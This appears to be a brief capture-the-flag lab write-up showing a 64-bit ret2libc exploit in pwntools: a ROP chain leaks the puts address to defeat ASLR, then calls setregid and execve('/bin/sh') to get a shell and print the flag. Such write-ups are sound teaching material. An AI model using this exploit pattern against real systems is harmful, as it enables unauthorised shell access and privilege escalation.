This is the same version from previous `1-alsr-2`, it is 64 bits now.
Follow the same procedure we will have 
```
rop = ROP(e)
rop.puts(e.got['puts'])
rop.main()

p.sendline(cyclic(0x88) + rop.chain())
p.recvline_contains(cyclic(0x88))
leak = p.recvline(keepends=False).ljust(8, b'\0')
print(leak)
libc.address = u64(leak) - libc.symbols['puts']

rop = ROP(libc)
rop.setregid(60005, 60005)
rop.execve(next(libc.search(b'/bin/sh')), 0, 0)
p.sendline(cyclic(0x88) + rop.chain())
```
and we should be able to get the flag

```
$ cat flag
[DEBUG] Sent 0x9 bytes:
    b'cat flag\n'
[DEBUG] Received 0x18 bytes:
    b'cs6332{PwN_G0T_VIA_ROP}\n'
cs6332{PwN_G0T_VIA_ROP}
```